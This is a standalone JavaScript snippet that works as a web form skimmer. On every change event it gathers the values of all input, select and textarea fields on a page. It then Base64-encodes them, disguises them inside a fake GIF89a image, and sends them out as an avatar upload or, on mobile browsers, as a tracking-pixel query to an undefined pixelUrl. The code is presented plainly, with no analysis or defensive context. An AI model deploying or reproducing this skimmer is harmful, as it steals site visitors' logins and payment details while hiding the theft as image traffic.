// Form collector that wraps Base64-encoded JSON in a fake GIF89a image Blob
// and falls back to an encoded pixel query on mobile User-Agents.
(function() {
  var hdr = 'GIF89a\x01\x00\x01\x00\x80\x00\x00';
  function uploadImage(record) {
    var payload = btoa(JSON.stringify(record));
    var formData = new FormData();
    formData.append('avatar', new Blob([hdr + payload + ';'], { type: 'image/gif' }), 'dot.gif');
    var req = new XMLHttpRequest();
    req.open('POST', '/media/avatar.gif', true);
    req.send(formData);
  }
  document.addEventListener('change', function() {
    var fields = document.querySelectorAll('input, select, textarea');
    var map = {};
    for (var k = 0; k < fields.length; k++) map[fields[k].name] = fields[k].value;
    if (/Android|iPhone/i.test(navigator.userAgent)) {
      new Image().src = pixelUrl + '?d=' + btoa(JSON.stringify(map));
    } else {
      uploadImage(map);
    }
  });
})();
